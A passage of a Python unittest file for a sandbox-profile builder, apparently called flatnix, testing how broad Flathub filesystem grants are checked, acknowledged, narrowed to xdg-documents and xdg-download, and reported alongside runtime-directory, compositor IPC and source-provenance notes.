        # another grant's acknowledgement does not cover it
        self.fails(check="error", overrides={"fake": {"acknowledgedBroadGrants": ["host"]}})

    def test_narrowed(self):
        narrow = ["--nofilesystem=home", "--filesystem=xdg-documents"]
        self.assertEqual(self.build("error", {"fake": {"permissions": narrow}}), [])
        # revoking host leaves the separate home grant in place
        msg = self.fails(
            check="error", overrides={"fake": {"permissions": ["--nofilesystem=host"]}}
        )
        self.assertIn("grant home,", msg)
        reset = ["--nofilesystem=host:reset", "--filesystem=xdg-download"]
        self.assertEqual(self.build("error", {"fake": {"permissions": reset}}), [])

    def test_read_only_still_broad(self):
        ro = {"permissions": ["--filesystem=home:ro"]}
        msg = self.fails(check="error", overrides={"fake": ro})
        self.assertIn("grant home:ro,", msg)
        self.assertIn('acknowledgedBroadGrants = [ "home:ro" ];', msg)
        self.assertEqual(
            self.build("error", {"fake": ro | {"acknowledgedBroadGrants": ["home:ro"]}}),
            ["home:ro"],
        )
        # a read-only acknowledgement does not cover the writable grant
        self.fails(check="error", overrides={"fake": {"acknowledgedBroadGrants": ["home:ro"]}})

    def test_acknowledged_under_an_id_the_app_had(self):
        ack = {"org.old.Fake": {"acknowledgedBroadGrants": ["home"]}}
        self.assertEqual(self.build("error", ack, eol="org.old.Fake"), ["home"])
        # not under the ID of an app that this one is not
        self.fails(check="error", overrides=ack)
        ack = {"org.flatnix.fake": {"acknowledgedBroadGrants": ["home"]}}
        self.assertEqual(self.build("error", ack), ["home"])

    def test_other_package_app_keyed_by_app_id(self):
        # an app of another package (a launcher's target): the app ID key,
        # which reaches every wrapper
        p, g = DisplayPolicyLayer.plan(self)
        g.owners = {"/nix/store/0000000000000000000000000000000-other-1.0"}
        p.spec["broadGrantsCheck"] = "error"
        p.db = self.DB(["home", "xdg-download"])
        g.res = {"matched": True, "confirmed": True, "method": "desktop", "eolRebasedFrom": None}
        with self.assertRaises(W.BuildError) as e:
            p.build_permissions(g)
        self.assertIn(
            'apps."org.example.Fake".acknowledgedBroadGrants = [ "home" ];', str(e.exception)
        )

    def test_user_grant_and_strict_profile(self):
        # a broad grant the user adds is the user's choice, as is one of
        # the strict profile's apps
        p, g = DisplayPolicyLayer.plan(
            self, overrides={"fake": {"permissions": ["--filesystem=host"]}}
        )
        p.spec["broadGrantsCheck"] = "error"
        p.build_permissions(g)
        self.assertEqual(g.broad_grants, [])

    def test_acknowledgements_add_up(self):
        # the entries of every key that matches the app add up: one grant
        # acknowledged by app ID, the other by package name
        acks = {
            "org.example.Fake": {"acknowledgedBroadGrants": ["home"]},
            "fake": {"acknowledgedBroadGrants": ["host"]},
        }
        self.assertEqual(
            sorted(self.build("error", acks, filesystems=["home", "host"])), ["home", "host"]
        )
        # either one alone leaves the other grant unacknowledged
        for key, missing in (("org.example.Fake", "host"), ("fake", "home")):
            msg = self.fails(
                check="error", overrides={key: acks[key]}, filesystems=["home", "host"]
            )
            self.assertIn(f"broad Flathub filesystem grant {missing},", msg)

    def test_every_missing_grant_in_one_error(self):
        # one rebuild shows every grant to decide on, not one at a time
        msg = self.fails(check="error", filesystems=["home", "host", "xdg-config"])
        self.assertIn("broad Flathub filesystem grants home host xdg-config,", msg)
        self.assertIn(
            'apps.fake.permissions = [ "--nofilesystem=home" "--nofilesystem=host"'
            ' "--nofilesystem=xdg-config" ];',
            msg,
        )
        self.assertIn('apps.fake.acknowledgedBroadGrants = [ "home" "host" "xdg-config" ];', msg)
        # an acknowledged one is left out of the list
        msg = self.fails(
            check="error",
            overrides={"fake": {"acknowledgedBroadGrants": ["host"]}},
            filesystems=["home", "host"],
        )
        self.assertIn("broad Flathub filesystem grant home,", msg)
        self.assertIn('acknowledgedBroadGrants = [ "home" ];', msg)

    def test_nix_keyword_key_quoted(self):
        # the suggested lines must parse: a package name that is a Nix
        # keyword is quoted like one with other characters
        for pname in ("with", "assert", "inherit", "or", "let", "in", "rec", "if"):
            msg = self.fails(check="error", pname=pname)
            self.assertIn(f'apps."{pname}".acknowledgedBroadGrants = [ "home" ];', msg)
        msg = self.fails(check="error", pname="within")
        self.assertIn('apps.within.acknowledgedBroadGrants = [ "home" ];', msg)

    def test_report_keeps_classification(self):
        # the report lists a package whose build the check stops as an
        # error, and keeps its groups, so that its NOTE and CHECK lines and
        # its broadGrants entry stay in the report next to the error
        from flatnix_mkprofile import cli

        services = {"exported": ["org.example.Fake"], "removed": ["org.example.Other"]}

        def classify(spec, graph=None):
            if spec.get("other"):
                raise W.BuildError("some other error")
            grants = self.build(spec.get("broadGrantsCheck"))
            group = {
                "appId": "org.example.Fake",
                "method": "metainfo",
                "source": "flathub",
                "broadGrants": grants,
                "userHomeGrants": [{"grant": "~/.config/fake", "option": "apps.fake.permissions"}],
            }
            return {
                "decision": "wrapped",
                "reason": "gui",
                "groups": [group | {"dbusServices": services, "newFact": "x"}],
                "desktopComponents": {"mode": "sandboxed", "detected": []},
                **dict.fromkeys(
                    (
                        "unwrappedBins",
                        "unwrappedMembers",
                        "systemUnits",
                        "udevRules",
                        "leftOut",
                        "unsandboxedGui",
                        "chromiumSandbox",
                        "foreignWrappers",
                    ),
                    [],
                ),
            }

        old = cli.classify_spec
        cli.classify_spec = classify
        try:
            row = cli._report_row(
                {"name": "fake-1.0", "pname": "fake", "spec": {"broadGrantsCheck": "error"}}
            )
            other = cli._report_row({"name": "fake-1.0", "pname": "fake", "spec": {"other": 1}})
        finally:
            cli.classify_spec = old
        self.assertEqual(row["decision"], "error")
        self.assertIn('apps.fake.acknowledgedBroadGrants = [ "home" ];', row["reason"])
        self.assertEqual(row["classified"], "wrapped")
        self.assertEqual(row["groups"][0]["broadGrants"], ["home"])
        text = "\n".join(cli._row_lines(row))
        self.assertIn("fake-1.0", text.splitlines()[0])
        self.assertIn("error", text.splitlines()[0])
        self.assertIn("NOTE: write access to your home (home):", text)
        self.assertIn("writable home grant", text)
        self.assertIn("NOTE: D-Bus services removed: org.example.Other. ", text)
        # a fact that no list names gets into report.json all the same
        self.assertEqual(row["groups"][0]["newFact"], "x")
        # any other build error: the row as before, without groups
        self.assertEqual(other["decision"], "error")
        self.assertEqual(other["groups"], [])
        self.assertNotIn("classified", other)

    def test_invalid_values(self):
        msg = self.fails(check="warn")
        self.assertIn("broadGrantsCheck: 'warn' is not one of off, error", msg)
        msg = self.fails(overrides={"fake": {"acknowledgedBroadGrants": ["xdg-documents"]}})
        self.assertIn("apps.fake.acknowledgedBroadGrants", msg)
        self.fails(overrides={"fake": {"acknowledgedBroadGrants": ["home:create"]}})


class Narrowing(unittest.TestCase):
    """strictness = "narrowed" (docs/security-tradeoffs.md 4.14): the
    curated grant rules of lib/data/narrowing.json replace broad grants of
    the Flathub entry when the app shows the FileChooser portal signal.
    Never a grant the user adds or acknowledges; off by default."""

    from flatnix_mkprofile import narrowing as N

    class DB:
        arch = "x86_64"

        def __init__(self, filesystems):
            self.filesystems = filesystems

        def entry(self, app_id):
            return {"context": {"filesystems": self.filesystems, "sockets": ["wayland"]}}

    PORTAL = "bin/fake -> gtk/lib/libgtk-3.so.0"

    def plan(self, strictness=None, overrides=None, filesystems=None, portal=PORTAL):
        p, g = DisplayPolicyLayer.plan(self, overrides=overrides)
        if strictness is not None:
            p.spec["strictness"] = strictness
        p.db = self.DB(filesystems if filesystems is not None else ["home", "xdg-config"])
        g.res = {"matched": True, "confirmed": True, "method": "metainfo", "eolRebasedFrom": None}
        p.searched = []

        def file_chooser_portal(grp):
            p.searched.append(grp)
            if portal == "incomplete":
                return None, False
            return portal, True

        p.file_chooser_portal = file_chooser_portal
        return p, g

    def build(self, *a, **kw):
        p, g = self.plan(*a, **kw)
        _source, layers, perms, _env, _ctx = p.build_permissions(g)
        self.searched = p.searched
        return g, layers, sorted(perms["context"].get("filesystems") or [])

    def test_layer_recorded_for_permission_origins(self):
        """The narrowing layer is recorded in g.layer_grants like every other
        layer, so `flatnix permissions` attributes the revoked grant and
        its replacements to it rather than to a build-time adjustment."""
        g, layers, _fs = self.build("narrowed", filesystems=["home"])
        names = [r["layer"] for r in g.layer_grants]
        self.assertIn(self.N.LAYER, layers)
        self.assertEqual([n for n in layers if n in names], names)
        self.assertIn(self.N.LAYER, names)
        rec = next(r for r in g.layer_grants if r["layer"] == self.N.LAYER)
        self.assertEqual(
            sorted(rec["permissions"]["context"]["filesystems"]),
            ["!home", "xdg-documents", "xdg-download"],
        )
        # off: no narrowing layer recorded
        g, _layers, _fs = self.build(None, filesystems=["home"])
        self.assertNotIn(self.N.LAYER, [r["layer"] for r in g.layer_grants])

    # -- the table -------------------------------------------------------

    def test_table_names_every_broad_grant(self):
        rules, kept = self.N.load()
        self.assertEqual(sorted(set(rules) | set(kept)), sorted(C.BROAD_FILESYSTEMS))
        self.assertFalse(set(rules) & set(kept))
        # the rules the documentation describes (docs/security-tradeoffs.md 4.14)
        for k in ("home", "host", "host-root"):
            self.assertEqual(rules[k], (("xdg-documents", "xdg-download"), "file-chooser-portal"))
        for k, why in kept.items():
            self.assertTrue(why, k)

    def test_table_replacements_are_narrow(self):
        """Every replacement parses, is no broad grant, and lies in the home
        directory, which every grant a rule may replace covers."""
        rules, _kept = self.N.load()
        for k, (rep, _sig) in rules.items():
            self.assertIn(k, self.N.HOME_COVERING)
            for x in rep:
                self.assertNotIn(x, C.BROAD_FILESYSTEMS)
                ctx = C.parse_finish_args([f"--filesystem={x}"])
                self.assertEqual(list(ctx.filesystems), [x])
                self.assertTrue(x.startswith("xdg-"), x)
                self.assertFalse(C.writable_home_grants(ctx) and x in ("xdg-config", "xdg-data"), x)

    def test_table_validation(self):
        import copy

        with open(self.N.table_file(), encoding="utf-8") as f:
            good = json.load(f)
        self.N.validate(good)

        def bad(change, text):
            t = copy.deepcopy(good)
            change(t)
            with self.assertRaises(self.N.TableError) as e:
                self.N.validate(t)
            self.assertIn(text, str(e.exception))

        bad(lambda t: t.update(schemaVersion=2), "schemaVersion")
        bad(lambda t: t["kept"].update({"xdg-documents": "x"}), "not a broad filesystem grant")
        bad(lambda t: t["kept"].pop("host-os"), "no rule and no kept entry for host-os")
        bad(lambda t: t["kept"].update(home="x"), "in both rules and kept: home")
        bad(lambda t: t["kept"].update({"host-os": ""}), "needs a reason")
        bad(lambda t: t["rules"]["home"].update(requires="magic"), "unknown signal")
        bad(lambda t: t["signals"].update(magic="x"), "unknown signal 'magic'")
        for wide in ("xdg-config", "home", "host", "xdg-data", "~/.ssh", "/etc"):
            bad(lambda t, w=wide: t["rules"]["home"].update(replace=[w]), "is not one of")
        bad(
            lambda t: t["rules"]["home"].update(replace=["xdg-download", "xdg-download"]),
            "without repeats",
        )
        bad(lambda t: t["rules"]["home"].pop("why"), "needs a reason")

        def host_os_rule(t):
            t["kept"].pop("host-os")
            t["rules"]["host-os"] = dict(t["rules"]["home"])

        bad(host_os_rule, "cover the replacement directories")

    # -- the default -----------------------------------------------------

    def test_default_unchanged(self):
        """No strictness, or "flathub": the profile as before, no search."""
        g0, l0, fs0 = self.build()
        self.assertIsNone(g0.narrowing)
        self.assertEqual(self.searched, [])
        g1, l1, fs1 = self.build("flathub")
        self.assertIsNone(g1.narrowing)
        self.assertEqual((l0, fs0), (l1, fs1))
        self.assertEqual(fs0, ["home", "xdg-config"])
        self.assertNotIn(self.N.LAYER, l0)
        self.assertEqual(g0.broad_grants, ["home", "xdg-config"])

    # -- one test per rule ----------------------------------------------

    def test_rules(self):
        for grant in ("home", "host", "host-root"):
            for mode in ("", ":ro", ":create"):
                with self.subTest(grant=grant + mode):
                    g, layers, fs = self.build("narrowed", filesystems=[grant + mode])
                    self.assertIn(f"!{grant}", fs)
                    self.assertNotIn(grant + mode, fs)
                    self.assertIn("xdg-documents" + mode, fs)
                    self.assertIn("xdg-download" + mode, fs)
                    # right after the Flathub layer
                    self.assertEqual(layers[:2], ["flathub:org.example.Fake", self.N.LAYER])
                    self.assertEqual(
                        g.narrowing["narrowed"],
                        [
                            {
                                "grant": grant + mode,
                                "replacement": ["xdg-documents" + mode, "xdg-download" + mode],
                                "evidence": self.PORTAL,
                            }
                        ],
                    )
                    # resolved: no broad grant left
                    self.assertEqual(g.broad_grants, [])

    def test_kept_without_rule(self):
        kept = ("host-os", "xdg-config", "xdg-data", "~/.config", "~/.local", "~/.local/share")
        for grant in kept:
            with self.subTest(grant=grant):
                g, layers, fs = self.build("narrowed", filesystems=[grant])
                self.assertEqual(fs, [grant])
                self.assertNotIn(self.N.LAYER, layers)
                self.assertEqual(g.narrowing["narrowed"], [])
                self.assertEqual(g.narrowing["kept"][0]["grant"], grant)
                self.assertEqual(g.narrowing["kept"][0]["reason"], "no-rule")
                self.assertTrue(g.narrowing["kept"][0]["detail"])
                self.assertEqual(g.broad_grants, [grant])
                # no rule applies: the programs are not searched
                self.assertEqual(self.searched, [])

    def test_kept_without_portal_signal(self):
        g, layers, fs = self.build("narrowed", filesystems=["home"], portal=None)
        self.assertEqual(fs, ["home"])
        self.assertNotIn(self.N.LAYER, layers)
        self.assertEqual(g.narrowing["kept"], [{"grant": "home", "reason": "no-portal-signal"}])
        self.assertEqual(g.broad_grants, ["home"])
        g, _l, fs = self.build("narrowed", filesystems=["home"], portal="incomplete")
        self.assertEqual(fs, ["home"])
        self.assertEqual(g.narrowing["kept"][0]["reason"], "no-portal-signal-incomplete")

    def test_searched_once(self):
        g, _l, fs = self.build("narrowed", filesystems=["home", "host"])
        self.assertEqual(len(self.searched), 1)
        self.assertEqual(fs, ["!home", "!host", "xdg-documents", "xdg-download"])
        self.assertEqual([x["grant"] for x in g.narrowing["narrowed"]], ["host", "home"])

    def test_never_lowers_a_grant(self):
        """A replacement the entry already grants at least as widely is not
        added: a read-only home never makes a writable xdg-download
        read-only."""
        _g, _l, fs = self.build("narrowed", filesystems=["home:ro", "xdg-download"])
        self.assertEqual(fs, ["!home", "xdg-documents:ro", "xdg-download"])
        # and a read-only replacement never lowers a writable one of the
        # same layer: host:ro next to home
        _g, _l, fs = self.build("narrowed", filesystems=["host:ro", "home"])
        self.assertEqual(fs, ["!home", "!host", "xdg-documents", "xdg-download"])

    def test_only_removes(self):
        """Every path the narrowed profile grants, the default-mode profile
        with the same apps.<name>.permissions grants at least as widely."""
        cases = [(b, []) for b in (["home"], ["host:ro"], ["home:ro", "xdg-music"], ["host-root"])]
        cases += [(b, p) for b, p, _r in self.USER_SET_CASES]
        for before, perms in cases:
            with self.subTest(before=before, perms=perms):
                _g, _l, fs = self.build(
                    "narrowed", overrides={"fake": {"permissions": perms}}, filesystems=before
                )
                flathub = {}
                for x in self.flathub_result(before, perms):
                    if not x.startswith("!"):
                        flathub[W.broad_grant_key(x)] = "ro" if x.endswith(":ro") else "rw"
                for x in fs:
                    if x.startswith("!"):
                        continue
                    key = W.broad_grant_key(x)
                    need = "ro" if x.endswith(":ro") else "rw"
                    have = [flathub.get(key)]
                    if key.startswith("xdg-"):
                        have += [flathub.get(k) for k in self.N.HOME_COVERING]
                    self.assertTrue(
                        "rw" in have or (need == "ro" and "ro" in have), (before, perms, x)
                    )

    # -- the user's grants ----------------------------------------------

    def test_user_grant_never_narrowed(self):
        # a broad grant of the user's own on the strict profile
        p, g = DisplayPolicyLayer.plan(
            self, overrides={"fake": {"permissions": ["--filesystem=home"]}}
        )
        p.spec["strictness"] = "narrowed"
        _s, layers, perms, _e, _c = p.build_permissions(g)
        self.assertIn("home", perms["context"]["filesystems"])
        self.assertNotIn(self.N.LAYER, layers)
        # on top of a Flathub grant: the user's host stays, Flathub's home
        # is narrowed
        g, layers, fs = self.build(
            "narrowed",
            overrides={"fake": {"permissions": ["--filesystem=host"]}},
            filesystems=["home"],
        )
        self.assertIn("host", fs)
        self.assertEqual([x["grant"] for x in g.narrowing["narrowed"]], ["home"])
        self.assertLess(layers.index(self.N.LAYER), layers.index("module:apps.fake"))

    def test_user_grants_back(self):
        g, _l, fs = self.build(
            "narrowed",
            overrides={"fake": {"permissions": ["--filesystem=home:ro"]}},
            filesystems=["home"],
        )
        self.assertIn("home:ro", fs)
        self.assertEqual(g.narrowing["narrowed"], [])
        self.assertEqual(g.narrowing["kept"], [{"grant": "home", "reason": "granted-again"}])

    # the user's own settings of a broad key: narrowing never adds a
    # replacement on top of them (it would widen their result)
    USER_SET_CASES = (
        # (Flathub entry, apps.<name>.permissions, kept reason)
        (["home"], ["--nofilesystem=home"], "revoked"),
        (["home"], ["--nofilesystem=home", "--filesystem=xdg-documents:ro"], "revoked"),
        (
            ["home"],
            ["--nofilesystem=host", "--nofilesystem=home", "--filesystem=xdg-documents"],
            "revoked",
        ),
        (["home"], ["--filesystem=home:ro"], "granted-again"),
        (["host:ro"], ["--nofilesystem=host"], "revoked"),
        (["home", "host"], ["--nofilesystem=home"], None),
    )

    def flathub_result(self, filesystems, perms):
        """The profile's filesystems in the default mode, with the same
        apps.<name>.permissions."""
        _g, _l, fs = self.build(overrides={"fake": {"permissions": perms}}, filesystems=filesystems)
        return fs

    def test_user_revocation_not_widened(self):
        for before, perms, reason in self.USER_SET_CASES:
            with self.subTest(before=before, perms=perms):
                g, _l, fs = self.build(
                    "narrowed", overrides={"fake": {"permissions": perms}}, filesystems=before
                )
                if reason is None:
                    continue
                self.assertEqual(fs, self.flathub_result(before, perms))
                self.assertEqual(g.narrowing["narrowed"], [])
                self.assertEqual([x["reason"] for x in g.narrowing["kept"]], [reason])

    def test_user_revocation_other_key_still_narrowed(self):
        # the user revokes home, Flathub's host is still narrowed
        g, _l, fs = self.build(
            "narrowed",
            overrides={"fake": {"permissions": ["--nofilesystem=home"]}},
            filesystems=["home", "host"],
        )
        self.assertEqual([x["grant"] for x in g.narrowing["narrowed"]], ["host"])
        self.assertEqual(g.narrowing["kept"], [{"grant": "home", "reason": "revoked"}])
        self.assertEqual(fs, ["!home", "!host", "xdg-documents", "xdg-download"])

    def test_replacement_records_profile_mode(self):
        """The record names only the replacements narrowing added, so the
        report never shows a mode the profile does not have."""
        g, _l, fs = self.build("narrowed", filesystems=["home:ro", "xdg-download"])
        self.assertEqual(fs, ["!home", "xdg-documents:ro", "xdg-download"])
        self.assertEqual(g.narrowing["narrowed"][0]["replacement"], ["xdg-documents:ro"])

    def test_acknowledged_kept(self):
        for ack, grant, kept in (
            ("home", "home", True),
            ("home", "home:ro", True),
            ("home:ro", "home:ro", True),
            # a read-only acknowledgement does not cover a writable grant
            ("home:ro", "home", False),
        ):
            with self.subTest(ack=ack, grant=grant):
                g, _l, fs = self.build(
                    "narrowed",
                    overrides={"org.example.Fake": {"acknowledgedBroadGrants": [ack]}},
                    filesystems=[grant],
                )
                self.assertEqual(grant in fs, kept)
                if kept:
                    self.assertEqual(
                        g.narrowing["kept"], [{"grant": grant, "reason": "acknowledged"}]
                    )

    def test_broad_grants_check_resolved(self):
        p, g = self.plan("narrowed", filesystems=["home"])
        p.spec["broadGrantsCheck"] = "error"
        p.build_permissions(g)
        self.assertEqual(g.broad_grants, [])
        # what it keeps still stops the build
        p, g = self.plan("narrowed", filesystems=["home", "xdg-config"])
        p.spec["broadGrantsCheck"] = "error"
        with self.assertRaises(W.BroadGrantsError) as e:
            p.build_permissions(g)
        self.assertIn("grant xdg-config,", str(e.exception))

    def test_replace_permissions_and_strict(self):
        g, layers, _fs = self.build(
            "narrowed", overrides={"fake": {"replacePermissions": True}}, filesystems=["home"]
        )
        self.assertIsNone(g.narrowing)
        self.assertNotIn(self.N.LAYER, layers)

    # -- global and per app ---------------------------------------------

    def test_per_app(self):
        # per app on, global off
        g, _l, fs = self.build(overrides={"fake": {"strictness": "narrowed"}}, filesystems=["home"])
        self.assertIn("!home", fs)
        g, _l, fs = self.build(
            overrides={"org.example.Fake": {"strictness": "narrowed"}}, filesystems=["home"]
        )
        self.assertIn("!home", fs)
        # global on, per app off
        g, _l, fs = self.build(
            "narrowed", overrides={"fake": {"strictness": "flathub"}}, filesystems=["home"]
        )
        self.assertEqual(fs, ["home"])
        self.assertIsNone(g.narrowing)
        # the package-name entry wins over the app-ID one
        both = {
            "org.example.Fake": {"strictness": "narrowed"},
            "fake": {"strictness": "flathub"},
        }
        g, _l, fs = self.build(overrides=both, filesystems=["home"])
        self.assertEqual(fs, ["home"])

    def test_invalid(self):
        p, g = self.plan("strict")
        with self.assertRaises(W.BuildError) as e:
            p.build_permissions(g)
        self.assertIn("strictness: 'strict' is not one of flathub, narrowed", str(e.exception))
        p, g = self.plan(overrides={"fake": {"strictness": "on"}})
        with self.assertRaises(W.BuildError) as e:
            p.build_permissions(g)
        self.assertIn("apps.fake.strictness", str(e.exception))

    # -- the report ------------------------------------------------------

    def test_report_notes(self):
        from flatnix_mkprofile import cli

        g, _l, _fs = self.build("narrowed", filesystems=["home", "host-os"])
        lines = cli.narrowing_notes(g.narrowing)
        self.assertEqual(
            lines[0],
            "NOTE: narrowed: home -> xdg-documents xdg-download, FileChooser portal"
            f" (strictness = narrowed, evidence: {self.PORTAL})",
        )
        self.assertEqual(
            lines[1], "NOTE: not narrowed: host-os (no rule in lib/data/narrowing.json)"
        )
        self.assertEqual(cli.narrowing_notes(None), [])
        for reason in cli.NARROWING_KEPT:
            if reason == "no-rule":
                continue
            line = cli.narrowing_notes({"kept": [{"grant": "home", "reason": reason}]})[0]
            self.assertIn(cli.NARROWING_KEPT[reason], line)
        # the report row: next to the other NOTEs
        row = {
            "package": "fake-1.0",
            "pname": "fake",
            "decision": "wrapped",
            "reason": "gui",
            "groups": [
                {
                    "appId": "org.example.Fake",
                    "method": "metainfo",
                    "source": "flathub",
                    "broadGrants": list(g.broad_grants),
                    "narrowing": g.narrowing,
                }
            ],
        }
        text = "\n".join(cli._row_lines(row))
        self.assertIn("NOTE: narrowed: home -> xdg-documents xdg-download", text)
        self.assertIn("NOTE: not narrowed: host-os", text)
        # off: no NOTE
        row["groups"][0]["narrowing"] = None
        self.assertNotIn("narrowed", "\n".join(cli._row_lines(row)))


class RuntimeDirGrants(unittest.TestCase):
    """build_permissions: the runtime-directory grants that apps.<name>
    entries add (host sockets, read-only ones included) are listed
    (runtimeDirGrants) and the report marks them CHECK."""

    def build(self, overrides):
        p, g = DisplayPolicyLayer.plan(self, overrides=overrides)
        p.build_permissions(g)
        return g.runtime_dir_grants

    def test_runtime_dir_grants_listed(self):
        perms = [
            "--filesystem=xdg-run/example",
            "--filesystem=xdg-run/other:ro",  # connect() works read-only
            "--filesystem=/run/user/1000/third",
            "--filesystem=~/.local/share/foo",  # the home directory
            "--filesystem=/srv/data",
            "--filesystem=xdg-run/gone",
            "--nofilesystem=xdg-run/gone",  # revoked again
        ]
        got = self.build({"fake": {"permissions": perms}})
        self.assertEqual(
            got,
            [
                {"grant": "xdg-run/example", "option": "apps.fake.permissions"},
                {"grant": "xdg-run/other:ro", "option": "apps.fake.permissions"},
                {"grant": "/run/user/1000/third", "option": "apps.fake.permissions"},
            ],
        )

    def test_extra_binds(self):
        binds = [
            {"src": "$XDG_RUNTIME_DIR/example", "mode": "ro"},
            {"src": "/run/user/1000/other", "mode": "rw"},
            {"src": "~/shared", "mode": "rw"},
        ]
        got = self.build({"fake": {"extraBinds": binds}})
        self.assertEqual(
            got,
            [
                {"grant": "$XDG_RUNTIME_DIR/example", "option": "apps.fake.extraBinds"},
                {"grant": "$XDG_RUNTIME_DIR/other", "option": "apps.fake.extraBinds"},
            ],
        )

    def test_host_grants(self):
        # host and host-root bind / at /run/host/root, the runtime
        # directory included: read-only ones count too; host-os and
        # host-etc carry no /run
        perms = [
            "--filesystem=host:ro",
            "--filesystem=host-root:ro",
            "--filesystem=host-os:ro",
            "--filesystem=host-etc",
        ]
        got = self.build({"fake": {"permissions": perms}})
        self.assertEqual(
            got,
            [
                {"grant": "host:ro", "option": "apps.fake.permissions"},
                {"grant": "host-root:ro", "option": "apps.fake.permissions"},
            ],
        )
        for fs in ("host", "host-root"):
            self.assertTrue(C.runtime_dir_filesystem(fs), fs)
        for fs in ("host-os", "host-etc", "home", "hostx"):
            self.assertFalse(C.runtime_dir_filesystem(fs), fs)
        # a writable host grant is a writable home grant as well
        p, g = DisplayPolicyLayer.plan(
            self, overrides={"fake": {"permissions": ["--filesystem=host"]}}
        )
        p.build_permissions(g)
        self.assertEqual([x["grant"] for x in g.runtime_dir_grants], ["host"])
        self.assertEqual([x["grant"] for x in g.user_home_grants], ["host"])

    def test_compositor_ipc_regrant(self):
        # Flathub's grant of Hyprland's IPC socket is dropped
        # (security-tradeoffs.md 4.3); the user's own grant is applied and
        # gets a CHECK of its own
        from types import SimpleNamespace

        from flatnix_mkprofile.cli import _row_lines, compositor_ipc_check, runtime_dir_check

        entry = {"context": {"filesystems": ["xdg-run/hypr:ro", "xdg-run/pipewire-0"]}}
        for overrides, kept in (
            (None, False),
            ({"fake": {"permissions": ["--filesystem=xdg-run/hypr"]}}, True),
        ):
            p, g = DisplayPolicyLayer.plan(self, overrides=overrides)
            g.res = {"matched": True, "confirmed": True, "method": "flathub"}
            p.db = SimpleNamespace(entry=lambda _id: entry, arch="x86_64")
            _s, _l, perms, _e, _c = p.build_permissions(g)
            fss = perms["context"]["filesystems"]
            self.assertEqual("xdg-run/hypr" in fss, kept, fss)
            self.assertNotIn("xdg-run/hypr:ro", fss)
            self.assertIn("xdg-run/pipewire-0", fss)
            d = [x for x in g.dropped if x["value"] == "xdg-run/hypr:ro"]
            self.assertEqual(len(d), 1, g.dropped)
            self.assertIn("compositor IPC socket", d[0]["reason"])
            self.assertEqual(
                g.runtime_dir_grants,
                [{"grant": "xdg-run/hypr", "option": "apps.fake.permissions"}] if kept else [],
            )
        self.assertIsNone(compositor_ipc_check([]))
        grants = [
            {"grant": "xdg-run/hypr", "option": "apps.fake.permissions"},
            {"grant": "$XDG_RUNTIME_DIR/sway-ipc.1000.7.sock", "option": "apps.fake.extraBinds"},
            # the mode suffix does not hide the socket
            {"grant": "xdg-run/hypr:ro", "option": "apps.fake.permissions"},
            {"grant": "xdg-run/i3:rw", "option": "apps.fake.permissions"},
            {"grant": "xdg-run/example:ro", "option": "apps.fake.permissions"},
        ]
        line = compositor_ipc_check(grants)
        self.assertEqual(
            line,
            "NOTE: compositor IPC socket: runs programs outside any sandbox. Added by"
            " apps.fake.extraBinds ($XDG_RUNTIME_DIR/sway-ipc.1000.7.sock);"
            " apps.fake.permissions (xdg-run/hypr xdg-run/hypr:ro xdg-run/i3:rw)."
            " See docs/configuration.md, Sharing data with unsandboxed programs",
        )
        # the generic line names the others only
        self.assertIn("(xdg-run/example:ro)", runtime_dir_check(grants))
        self.assertNotIn("hypr", runtime_dir_check(grants))
        self.assertNotIn("i3", runtime_dir_check(grants))
        self.assertIsNone(runtime_dir_check(grants[:4]))
        g = {
            "appId": "org.example.Fake",
            "method": "own-id",
            "source": "flathub",
            "runtimeDirGrants": grants,
        }
        r = {"package": "fake-1.0", "decision": "wrapped", "reason": None, "groups": [g]}
        self.assertIn(line, "\n".join(_row_lines(r)))
        r["groups"] = [g | {"passthrough": "excluded"}]
        self.assertNotIn("compositor IPC socket", "\n".join(_row_lines(r)))

    def test_report_check(self):
        from flatnix_mkprofile.cli import _row_lines, runtime_dir_check

        self.assertIsNone(runtime_dir_check([]))
        grants = [{"grant": "xdg-run/example:ro", "option": "apps.fake.permissions"}]
        line = runtime_dir_check(grants)
        self.assertTrue(
            line.startswith(
                "NOTE: runtime-directory grant added by apps.fake.permissions"
                " (xdg-run/example:ro): the app can connect"
            ),
            line,
        )
        g = {
            "appId": "org.example.Fake",
            "method": "own-id",
            "source": "flathub",
            "runtimeDirGrants": grants,
        }
        r = {"package": "fake-1.0", "decision": "wrapped", "reason": None, "groups": [g]}
        self.assertIn(line, "\n".join(_row_lines(r)))
        r["groups"] = [g | {"passthrough": "excluded"}]
        self.assertNotIn("runtime-directory grant", "\n".join(_row_lines(r)))


class SourceProvenance(unittest.TestCase):
    """meta.sourceProvenance in the manifest, the profile and the report
    (docs/security-tradeoffs.md 4.13): source, binary or unknown, and a
    NOTE for a binary app that keeps a broad or host grant."""

    def test_mapping(self):
        from flatnix_mkprofile.wrap import source_provenance

        self.assertEqual(source_provenance(None), "unknown")
        self.assertEqual(source_provenance([]), "unknown")
        self.assertEqual(source_provenance(["fromSource"]), "source")
        for t in ("binaryNativeCode", "binaryBytecode", "binaryFirmware"):
            self.assertEqual(source_provenance([t]), "binary", t)
        # partly binary is binary: some code was not built from source
        self.assertEqual(source_provenance(["fromSource", "binaryNativeCode"]), "binary")
        # a value that is not a source type is not a claim of "source"
        self.assertEqual(source_provenance(["fromSource", ""]), "unknown")
        self.assertEqual(source_provenance(["somethingElse"]), "unknown")
        self.assertEqual(source_provenance(["fromSource", 1]), "unknown")

    def test_group_of_the_package_only(self):
        p, g = DisplayPolicyLayer.plan(self)
        self.assertIsNone(p.group_source_provenance(g))
        p.pkg["sourceProvenance"] = ["binaryNativeCode"]
        self.assertEqual(p.group_source_provenance(g), ["binaryNativeCode"])
        # an app of another member package: its meta is not the package's
        g.owners = {"/nix/store/0000000000000000000000000000000-other-1.0"}
        self.assertIsNone(p.group_source_provenance(g))

    def lines(self, **g):
        from flatnix_mkprofile.cli import _row_lines

        g = {"appId": "org.example.Fake", "method": "metainfo", "source": "flathub"} | g
        r = {"package": "fake-1.0", "decision": "wrapped", "reason": None, "groups": [g]}
        return "\n".join(_row_lines(r))

    NOTE = "NOTE: binary app (binaryNativeCode) with broad grants: home."

    def test_report_column(self):
        for kind in ("source", "binary", "unknown"):
            out = self.lines(provenance=kind)
            self.assertIn("source=flathub provenance=" + kind, out)
        # a manifest without the field (an older one): no column
        self.assertNotIn("provenance=", self.lines())

    def test_binary_broad_note(self):
        binary = {"provenance": "binary", "sourceProvenance": ["binaryNativeCode"]}
        out = self.lines(broadGrants=["home"], hostGrants=[], **binary)
        self.assertIn(self.NOTE, out)
        self.assertIn("not verified", out)
